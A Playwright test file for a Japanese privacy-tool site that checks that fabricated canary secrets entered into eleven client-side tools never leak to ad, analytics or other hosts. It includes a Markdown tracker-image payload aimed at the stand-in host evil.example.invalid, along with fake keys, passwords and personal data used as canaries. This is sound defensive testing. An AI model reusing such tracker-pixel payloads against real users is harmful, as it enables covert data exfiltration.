import fs from 'node:fs'
import path from 'node:path'
import { expect, test, type Page } from '@playwright/test'
import { PDFDocument, StandardFonts, rgb } from 'pdf-lib'
import { AD_PAGE_CSP, BASELINE_CSP } from '../../scripts/ads-csp.mjs'
import { CONFIDENTIAL_TOOL_SLUGS, isAdEligiblePath, isAnalyticsEligiblePath } from '../../src/config/ads'
import { resolveHeaders } from './support/headers'
import { ALL_ROUTES } from './support/site'

/**
 * このテストは外部通信をすべて遮断して実行する。証明できるのは「広告・解析タグを有効にした構成でも、
 * 当サイトのコードが入力内容を送信しないこと」までで、実際の広告コードの挙動は対象外（#94）。
 */
const BUILT_HEADERS = fs.readFileSync(
  path.join(process.cwd(), process.env.ASTRO_OUT_DIR || 'dist-ads', '_headers'),
  'utf-8'
)
const STRICT_CSP = resolveHeaders(
  fs.readFileSync(path.join(process.cwd(), 'public', '_headers'), 'utf-8'),
  '/about/'
)['content-security-policy']

const EXPECTED_ADSENSE_CLIENT = 'ca-pub-0000000000000000'
const EXPECTED_GA_ID = 'G-TEMOTOBOXTEST'

const ALLOWED_EXTERNAL_HOSTS = new Set([
  'www.googletagmanager.com',
  'www.google-analytics.com',
  'region1.google-analytics.com',
  'pagead2.googlesyndication.com',
  'googleads.g.doubleclick.net',
  'adservice.google.com',
])

const CANARY_SECRETS = [
  'canary-pii-9911@secret-corp.example',
  'secret-corp.example',
  'sk-proj-canary991122334455667788',
  '株式会社カナリア機密工業',
  '機密太郎',
  '090-9911-2233',
  'hanako@example.co.jp',
  'ichiro@example.co.jp',
  'misaki@example.co.jp',
  '佐藤 花子',
  'CANARY_MD_BOARD_MEMO_5533',
  'CANARY_MD_TRACKER_5533',
  'evil.example.invalid',
  'demo_api_key_sample_99112233',
  'p@ss#word123',
  'MIIEvQIBADANBgkqhkiG9w0',
  'SUPER_SECRET_CANARY_KEY',
  'canary_secret_token_8822991100',
  'CANARY_PDF_SECRET_CONFIDENTIAL_8811',
  'canary-pdf-8811@secret-corp.example',
  '090-8811-2233',
  'sk-proj-canarypdf88112233445566',
  'CanaryPdfAuthor_8811',
  'CANARY_ORGANIZER_SECRET_9922',
  'CanaryOrgAuthor_9922',
  'canary-organizer-9922@secret-corp.example',
  'CANARY_CLEANER_CONFIDENTIAL_6655',
  'CanaryCorp_WiFi',
  'CanaryWifiPass_9944_Secret',
  'CANARY_QR_TOKEN_9944',
  'CanaryDiagPass_9944_UltraSecret!',
  'CanarySecret_Holiday_7766',
  'CANARY_REGEX_SECRET_8877',
  'canary-regex-8877@secret-corp.example',
  'CANARY_REGEX_PATTERN_8877',
  'CANARY_REGEX_REPLACE_8877',
]

interface RecordedRequest {
  url: string
  hostname: string
  isExternal: boolean
  method: string
  headersSerialized: string
  postData: string
}

function safeDecode(value: string): string {
  try {
    return decodeURIComponent(value)
  } catch {
    return value
  }
}

function buildCanaryVariants(secrets: string[]): { secret: string; variant: string }[] {
  const variants: { secret: string; variant: string }[] = []
  for (const secret of secrets) {
    const rawSet = new Set<string>([
      secret,
      secret.toLowerCase(),
      encodeURIComponent(secret),
      encodeURIComponent(secret).toLowerCase(),
    ])
    if (/^[\x20-\x7e]+$/.test(secret) && secret.length >= 8) {
      const b64 = Buffer.from(secret, 'utf-8').toString('base64')
      const b64NoPad = b64.replace(/=+$/, '')
      rawSet.add(b64)
      rawSet.add(b64NoPad)
    }
    for (const v of rawSet) {
      if (v) variants.push({ secret, variant: v })
    }
  }
  return variants
}

function isExpectedBlockedResourceConsoleError(text: string, locationUrl: string): boolean {
  if (!/net::ERR_(?:BLOCKED_BY_CLIENT|FAILED)|Failed to load resource/i.test(text)) {
    return false
  }
  if (!locationUrl) return true
  try {
    const host = new URL(locationUrl).hostname
    return ALLOWED_EXTERNAL_HOSTS.has(host)
  } catch {
    return false
  }
}

async function setupAdSandbox(page: Page, overrideHeaders: Record<string, string> = {}) {
  const requests: RecordedRequest[] = []
  const externalHosts = new Set<string>()
  const unexpectedConsoleErrors: string[] = []
  const pageErrors: string[] = []
  const dataLayerSnapshots: { route: string; serialized: string }[] = []

  page.on('pageerror', (err) => {
    pageErrors.push(err.message)
  })

  page.on('console', (msg) => {
    if (msg.type() === 'error') {
      const text = msg.text()
      const locUrl = msg.location()?.url || ''
      if (!isExpectedBlockedResourceConsoleError(text, locUrl)) {
        unexpectedConsoleErrors.push(`${text} (${locUrl || 'unknown'})`)
      }
    }
  })

  await page.route('**/*', async (route) => {
    const req = route.request()
    const url = req.url()
    if (url.startsWith('data:') || url.startsWith('blob:')) {
      await route.continue()
      return
    }

    const parsed = new URL(url)
    const isLocal = parsed.hostname === '127.0.0.1' || parsed.hostname === 'localhost'
    const isExternal = !isLocal
    const headers = req.headers()

    requests.push({
      url,
      hostname: parsed.hostname,
      isExternal,
      method: req.method(),
      headersSerialized: JSON.stringify(headers),
      postData: req.postData() || '',
    })

    if (isExternal) {
      externalHosts.add(parsed.hostname)
      await route.abort('blockedbyclient')
      return
    }

    if (req.resourceType() === 'document') {
      const response = await route.fetch()
      await route.fulfill({
        response,
        headers: { ...response.headers(), ...resolveHeaders(BUILT_HEADERS, parsed.pathname), ...overrideHeaders },
      })
      return
    }

    await route.continue()
  })

  const snapshotDataLayer = async (routePath: string) => {
    const serialized = await page.evaluate(() => {
      const dl = (window as unknown as { dataLayer?: unknown[] }).dataLayer || []
      try {
        return JSON.stringify(dl)
      } catch {
        return String(dl)
      }
    })
    dataLayerSnapshots.push({ route: routePath, serialized })
  }

  return {
    requests,
    externalHosts,
    unexpectedConsoleErrors,
    pageErrors,
    dataLayerSnapshots,
    snapshotDataLayer,
  }
}

test('loads ad/analytics scripts and the relaxed CSP only on eligible pages', async ({ page }) => {
  const sandbox = await setupAdSandbox(page)
  const adPages: string[] = []
  for (const route of ALL_ROUTES) {
    const before = sandbox.requests.length
    const res = await page.goto(route, { waitUntil: 'networkidle' })
    const headers = res?.headers() ?? {}
    const gaScripts = await page.locator('script[src*="googletagmanager.com/gtag/js"]').count()
    expect(gaScripts, route).toBe(isAnalyticsEligiblePath(route) ? 1 : 0)
    if (!isAnalyticsEligiblePath(route)) {
      const external = sandbox.requests.slice(before).filter((r) => r.isExternal)
      expect(external.map((r) => r.url), `${route} must contact no third party`).toEqual([])
      expect(await page.evaluate(() => 'dataLayer' in window), route).toBe(false)
    }
    const adScripts = await page.locator('script[src*="adsbygoogle.js"]').count()
    if (adScripts > 0) adPages.push(route)
    expect(adScripts, route).toBe(isAdEligiblePath(route) ? 1 : 0)
    if (isAdEligiblePath(route)) {
      expect(headers['content-security-policy'], route).toBe(BASELINE_CSP)
      expect(headers['content-security-policy-report-only'], route).toBe(AD_PAGE_CSP)
    } else {
      expect(headers['content-security-policy'], route).toBe(STRICT_CSP)
      expect(headers['content-security-policy-report-only'], route).toBeUndefined()
    }
  }
  expect(adPages).toHaveLength(ALL_ROUTES.length - 4 - CONFIDENTIAL_TOOL_SLUGS.length)
})

test('keeps ad pages working when the relaxed CSP is enforced', async ({ page }) => {
  const sandbox = await setupAdSandbox(page, { 'content-security-policy': AD_PAGE_CSP })
  const violations: string[] = []
  await page.exposeFunction('__reportCspViolation', (v: string) => violations.push(v))
  await page.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', (e) => {
      const w = window as unknown as { __reportCspViolation: (v: string) => void }
      w.__reportCspViolation(`${e.effectiveDirective} blocked ${e.blockedURI}`)
    })
  })
  for (const route of ALL_ROUTES.filter(isAdEligiblePath)) {
    const res = await page.goto(route, { waitUntil: 'networkidle' })
    expect(res?.headers()['content-security-policy'], route).toBe(AD_PAGE_CSP)
  }
  await page.goto('/tools/pdf-organizer/', { waitUntil: 'networkidle' })
  await page.getByTestId('load-sample-pdfs-btn').click()
  await page.getByTestId('generate-organized-pdf-btn').click()
  await expect(page.getByTestId('download-organized-pdf').first()).toBeVisible({ timeout: 20000 })
  expect(violations).toEqual([])
  expect(sandbox.pageErrors).toEqual([])

  // 陽性対照: 維持している制限（object-src 'none'）の違反は検出できる
  await page.evaluate(() => {
    const o = document.createElement('object')
    o.data = '/favicon.svg'
    document.body.appendChild(o)
  })
  await expect.poll(() => violations.join()).toContain('object-src')
})

test('proves zero input data leakage across all 11 tools even when AdSense and GA4 scripts are enabled', async ({
  page,
}) => {
  await page.setViewportSize({ width: 1280, height: 800 })
  const sandbox = await setupAdSandbox(page)

  // 0. トップページで AdSense / GA4 スクリプト有効化および dataLayer 初期化を検証
  await page.goto('/', { waitUntil: 'networkidle' })
  await expect(
    page.locator(
      `script[src*="pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=${EXPECTED_ADSENSE_CLIENT}"]`
    )
  ).toHaveCount(1)
  await expect(
    page.locator(`script[src*="googletagmanager.com/gtag/js?id=${EXPECTED_GA_ID}"]`)
  ).toHaveCount(1)
  await sandbox.snapshotDataLayer('/')
  expect(sandbox.dataLayerSnapshots[0].serialized).toContain(EXPECTED_GA_ID)

  // 1. AI PII Masker
  await page.goto('/tools/ai-pii-masker/', { waitUntil: 'networkidle' })
  await page.getByRole('button', { name: 'サンプル文を試す' }).click()
  await page
    .locator('#pii-source-textarea')
    .fill(
      '株式会社カナリア機密工業の機密太郎様 (canary-pii-9911@secret-corp.example / 090-9911-2233) API_KEY=sk-proj-canary991122334455667788'
    )
  const piiMasked = await page.locator('#pii-masked-textarea').inputValue()
  expect(piiMasked).toContain('[ORG_1]の[PERSON_1]')
  expect(piiMasked).toContain('[EMAIL_1]')
  expect(piiMasked).toContain('[TEL_1]')
  expect(piiMasked).toContain('[SECRET_1]')
  expect(piiMasked).not.toContain('canary-pii-9911@secret-corp.example')
  await sandbox.snapshotDataLayer('/tools/ai-pii-masker/')

  // 2. CSV Encoding Fixer
  await page.goto('/tools/csv-encoding-fixer/', { waitUntil: 'networkidle' })
  await page.getByRole('button', { name: 'Shift-JIS サンプルCSVを試す' }).click()
  await expect(page.getByText('佐藤 花子')).toBeVisible()
  await page.getByLabel('氏名の扱い').selectOption('mask')
  await expect(page.getByRole('cell', { name: '***' }).first()).toBeVisible()
  await sandbox.snapshotDataLayer('/tools/csv-encoding-fixer/')

  // 4. Image EXIF Cleaner
  await page.goto('/tools/image-exif-cleaner/', { waitUntil: 'networkidle' })
  await page.getByRole('button', { name: 'GPS/EXIF入りサンプル画像で検証' }).click()
  const card = page.getByTestId('cleaned-image-card').first()
  await expect(card).toContainText('GPS位置情報IFD (0x8825)')
  await expect(card).toContainText('削除後再検査: 検出 0 件 (安全)')
  await sandbox.snapshotDataLayer('/tools/image-exif-cleaner/')

  // 5. AI Markdown Formatter（外部トラッカー画像も挿入して遮断証明）
  await page.goto('/tools/ai-markdown-formatter/', { waitUntil: 'networkidle' })
  await page
    .locator('#md-source-input')
    .fill(
      '# CANARY_MD_BOARD_MEMO_5533\n\n| 項目 | 値 |\n| :--- | :--- |\n| 区分 | 社外秘 |\n\n![leak](https://evil.example.invalid/pixel?token=CANARY_MD_TRACKER_5533)'
    )
  await expect(page.getByTestId('md-security-notice')).toContainText(
    '外部画像の自動読み込み（1件）'
  )
  const targetGroup = page.getByRole('group', { name: '出力先の選択' })
  await targetGroup.getByRole('button', { name: /Excel表抽出/ }).click()
  await targetGroup.getByRole('button', { name: 'Slack' }).click()
  await targetGroup.getByRole('button', { name: 'メール・平文' }).click()
  expect(await page.locator('#md-plain-output').inputValue()).toContain(
    'CANARY_MD_BOARD_MEMO_5533'
  )
  await sandbox.snapshotDataLayer('/tools/ai-markdown-formatter/')

  // 6. Config Sanitizer
  await page.goto('/tools/config-sanitizer/', { waitUntil: 'networkidle' })
  await page.getByRole('button', { name: 'サンプルを試す' }).click()
  await page
    .locator('#config-source-input')
    .fill('NODE_ENV=production\nSUPER_SECRET_CANARY_KEY=canary_secret_token_8822991100')
  const configOut = await page.locator('#config-sanitized-output').inputValue()
  expect(configOut).toContain('SUPER_SECRET_CANARY_KEY="<REDACTED>"')
  expect(configOut).not.toContain('canary_secret_token_8822991100')
  const outputFormatGroup = page.getByRole('group', { name: '出力形式' })
  await outputFormatGroup.getByRole('button', { name: 'YAML' }).click()
  await outputFormatGroup.getByRole('button', { name: 'JSON' }).click()
  await sandbox.snapshotDataLayer('/tools/config-sanitizer/')

  // 7. PDF Redactor（カナリア文字列＋Authorメタデータ入りPDFを実アップロードして墨消し・再検査）
  const canaryPdfDoc = await PDFDocument.create()
  canaryPdfDoc.setTitle('CANARY_PDF_SECRET_CONFIDENTIAL_8811')
  canaryPdfDoc.setAuthor('CanaryPdfAuthor_8811')
  const pdfFont = await canaryPdfDoc.embedFont(StandardFonts.Helvetica)
  const pdfPage = canaryPdfDoc.addPage([595, 842])
  pdfPage.drawText(
    'Email: canary-pdf-8811@secret-corp.example Tel: 090-8811-2233 Key: sk-proj-canarypdf88112233445566',
    { x: 40, y: 740, size: 11, font: pdfFont, color: rgb(0, 0, 0) }
  )
  const canaryPdfBytes = await canaryPdfDoc.save()

  await page.goto('/tools/pdf-redactor/', { waitUntil: 'networkidle' })
  await page.getByTestId('pdf-file-input').setInputFiles({
    name: 'CANARY_PDF_SECRET_CONFIDENTIAL_8811.pdf',
    mimeType: 'application/pdf',
    buffer: Buffer.from(canaryPdfBytes),
  })
  await expect(page.getByTestId('pdf-before-summary')).toBeVisible()
  await page.getByRole('button', { name: /PII候補を一括黒塗り/ }).click()
  await page.getByTestId('generate-redacted-pdf-btn').click()
  await expect(page.getByTestId('pdf-redacted-result')).toBeVisible({ timeout: 20000 })
  await expect(page.getByTestId('pdf-after-text-chars')).toContainText('0 文字')
  await expect(page.getByTestId('pdf-after-metadata-count')).toContainText('0 件')
  await sandbox.snapshotDataLayer('/tools/pdf-redactor/')

  // 8. PDF Organizer（カナリア入り2ファイルをアップロードし、結合・分割ZIP・匿名ファイル名で漏洩ゼロ検証）
  const orgPdf1 = await PDFDocument.create()
  orgPdf1.setTitle('CANARY_ORGANIZER_SECRET_9922')
  orgPdf1.setAuthor('CanaryOrgAuthor_9922')
  const orgFont1 = await orgPdf1.embedFont(StandardFonts.Helvetica)
  const orgPage1 = orgPdf1.addPage([595, 842])
  orgPage1.drawText('Secret Contact: canary-organizer-9922@secret-corp.example', {
    x: 40,
    y: 740,
    size: 11,
    font: orgFont1,
    color: rgb(0, 0, 0),
  })
  const orgPdf1Bytes = await orgPdf1.save()

  const orgPdf2 = await PDFDocument.create()
  orgPdf2.setTitle('CANARY_ORGANIZER_APPENDIX_9922')
  const orgFont2 = await orgPdf2.embedFont(StandardFonts.Helvetica)
  const orgPage2 = orgPdf2.addPage([842, 595])
  orgPage2.drawText('Appendix: CANARY_ORGANIZER_SECRET_9922', {
    x: 40,
    y: 440,
    size: 11,
    font: orgFont2,
    color: rgb(0, 0, 0),
  })
  const orgPdf2Bytes = await orgPdf2.save()

  await page.goto('/tools/pdf-organizer/', { waitUntil: 'networkidle' })
  await page.getByTestId('organizer-file-input').setInputFiles([
    {
      name: 'CANARY_ORGANIZER_SECRET_9922_1.pdf',
      mimeType: 'application/pdf',
      buffer: Buffer.from(orgPdf1Bytes),
    },
    {
      name: 'CANARY_ORGANIZER_SECRET_9922_2.pdf',
      mimeType: 'application/pdf',
      buffer: Buffer.from(orgPdf2Bytes),
    },
  ])
  await expect(page.getByTestId('organizer-before-summary')).toBeVisible()
  await page.getByTestId('generate-organized-pdf-btn').click()
  await expect(page.getByTestId('organizer-output-result')).toBeVisible({ timeout: 20000 })
  await expect(page.getByTestId('organizer-after-risk-count')).toContainText('0 件')
  await sandbox.snapshotDataLayer('/tools/pdf-organizer/')

  // 9. Text Cleaner
  await page.goto('/tools/text-cleaner/', { waitUntil: 'networkidle' })
  await page
    .locator('#text-cleaner-input')
    .fill('\u2F24阪 CANARY_CLEANER_CONFIDENTIAL_6655\u200B \u3231テスト')
  await page
    .getByRole('group', { name: '用途プリセット' })
    .getByRole('button', { name: 'フォーム・CSV提出' })
    .click()
  const cleanerOut = await page.locator('#text-cleaner-output').inputValue()
  expect(cleanerOut).toContain('大阪 CANARY_CLEANER_CONFIDENTIAL_6655 (株)テスト')
  await sandbox.snapshotDataLayer('/tools/text-cleaner/')

  // 10. Offline QR & Password（Wi-Fi鍵・非公開ステージングURL・診断パスワードの非漏洩＆ストレージ非残留検証）
  await page.goto('/tools/offline-qr-password/', { waitUntil: 'networkidle' })
  await page.locator('#wifi-ssid-input').fill('CanaryCorp_WiFi;9944')
  await page
    .locator('#wifi-password-input')
    .fill('CanaryWifiPass_9944_Secret:Key')
  await expect(page.getByTestId('qr-preview-svg')).toBeVisible()

  await page
    .getByRole('group', { name: 'QRコードの種類' })
    .getByRole('button', { name: 'URL・テキスト' })
    .click()
  await page
    .locator('#qr-text-input')
    .fill(
      'https://staging-canary-9944.secret-corp.invalid/auth?token=CANARY_QR_TOKEN_9944'
    )
  await expect(page.getByTestId('qr-preview-svg')).toBeVisible()

  await page
    .getByRole('tablist', { name: '機能モード切替' })
    .getByRole('tab', { name: 'パスワード生成・診断' })
    .click()
  await page
    .locator('#pw-target-input')
    .fill('CanaryDiagPass_9944_UltraSecret!')
  await page.getByRole('button', { name: 'スマホ読取QR' }).click()
  await expect(page.getByTestId('pw-transfer-qr-box')).toBeVisible()

  const qrStorageLeakCheck = await page.evaluate(() => ({
    localLen: window.localStorage.length,
    sessionLen: window.sessionStorage.length,
    search: window.location.search,
    hash: window.location.hash,
  }))
  expect(qrStorageLeakCheck).toEqual({
    localLen: 0,
    sessionLen: 0,
    search: '',
    hash: '',
  })
  await sandbox.snapshotDataLayer('/tools/offline-qr-password/')

  // 11. JP Business Days（独自休業日メモの非漏洩＆ストレージ非汚染検証）
  await page.goto('/tools/jp-business-days/', { waitUntil: 'networkidle' })
  await page.getByTestId('custom-rules-summary').click()
  await page
    .locator('#custom-holidays-input')
    .fill('2026-12-10 CanarySecret_Holiday_7766')
  await page.getByRole('button', { name: '連休サンプルを試す' }).click()
  await expect(page.getByTestId('offset-target-date')).toContainText(
    '2026年9月30日（水）'
  )

  const bizStorageLeakCheck = await page.evaluate(() => ({
    localLen: window.localStorage.length,
    sessionLen: window.sessionStorage.length,
    search: window.location.search,
    hash: window.location.hash,
  }))
  expect(bizStorageLeakCheck).toEqual({
    localLen: 0,
    sessionLen: 0,
    search: '',
    hash: '',
  })
  await sandbox.snapshotDataLayer('/tools/jp-business-days/')

  // 12. Regex Tester JP（パターン・検証テキスト・置換文字列の3入力すべてで非漏洩＆ストレージ非汚染検証）
  await page.goto('/tools/regex-tester-jp/', { waitUntil: 'networkidle' })
  await page
    .getByTestId('regex-pattern-input')
    .fill('(CANARY_REGEX_PATTERN_8877|[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,})')
  await page
    .getByTestId('regex-test-text')
    .fill(
      '機密検証: CANARY_REGEX_SECRET_8877 / CANARY_REGEX_PATTERN_8877 / 連絡先 canary-regex-8877@secret-corp.example'
    )
  await expect(page.getByTestId('regex-match-count-badge')).toContainText(
    '2 件一致'
  )

  const regexTabs = page.getByRole('tablist', { name: '検証結果表示切替' })
  await regexTabs.getByRole('tab', { name: '置換シミュレーター' }).click()
  await page
    .getByTestId('regex-replacement-input')
    .fill('[MASKED:CANARY_REGEX_REPLACE_8877]')
  await expect(page.getByTestId('regex-replace-output')).toHaveValue(
    /\[MASKED:CANARY_REGEX_REPLACE_8877\]/
  )
  await regexTabs.getByRole('tab', { name: '実装コード・関数出力' }).click()
  await expect(page.getByTestId('regex-snippets-panel')).toBeVisible()

  const regexStorageLeakCheck = await page.evaluate(() => ({
    localLen: window.localStorage.length,
    sessionLen: window.sessionStorage.length,
    search: window.location.search,
    hash: window.location.hash,
  }))
  expect(regexStorageLeakCheck).toEqual({
    localLen: 0,
    sessionLen: 0,
    search: '',
    hash: '',
  })
  await sandbox.snapshotDataLayer('/tools/regex-tester-jp/')

  // 検証1: AdSense と GA4 の外部リクエスト試行が実際に発生・捕捉されていること
  expect(
    sandbox.externalHosts.has('pagead2.googlesyndication.com'),
    'Expected AdSense script request attempt to be captured'
  ).toBe(true)
  expect(
    sandbox.externalHosts.has('www.googletagmanager.com'),
    'Expected GA4 script request attempt to be captured'
  ).toBe(true)

  // 検証2: 許可された解析・広告ホスト以外（evil.example.invalid 等）への通信試行が 0 件であること
  for (const host of sandbox.externalHosts) {
    expect(
      ALLOWED_EXTERNAL_HOSTS.has(host),
      `Unexpected external host contacted: ${host}`
    ).toBe(true)
  }

  // 検証3: 全リクエスト（ローカル・外部）および window.dataLayer にカナリア入力値が一切漏洩していないこと
  const canaryVariants = buildCanaryVariants(CANARY_SECRETS)
  for (const req of sandbox.requests) {
    const decodedUrl = safeDecode(req.url)
    const haystack = [
      req.url,
      decodedUrl,
      req.headersSerialized,
      req.postData,
      safeDecode(req.postData),
    ].join('\n')

    for (const { secret, variant } of canaryVariants) {
      expect(
        haystack.includes(variant),
        `Canary secret "${secret}" (variant "${variant}") leaked in ${req.method} ${req.url}`
      ).toBe(false)
    }
  }

  for (const snap of sandbox.dataLayerSnapshots) {
    for (const { secret, variant } of canaryVariants) {
      expect(
        snap.serialized.includes(variant),
        `Canary secret "${secret}" leaked in window.dataLayer on ${snap.route}`
      ).toBe(false)
    }
  }

  // 検証4: 予期しないJSエラー・コンソールエラー0件
  expect(sandbox.pageErrors).toEqual([])
  expect(sandbox.unexpectedConsoleErrors).toEqual([])
})
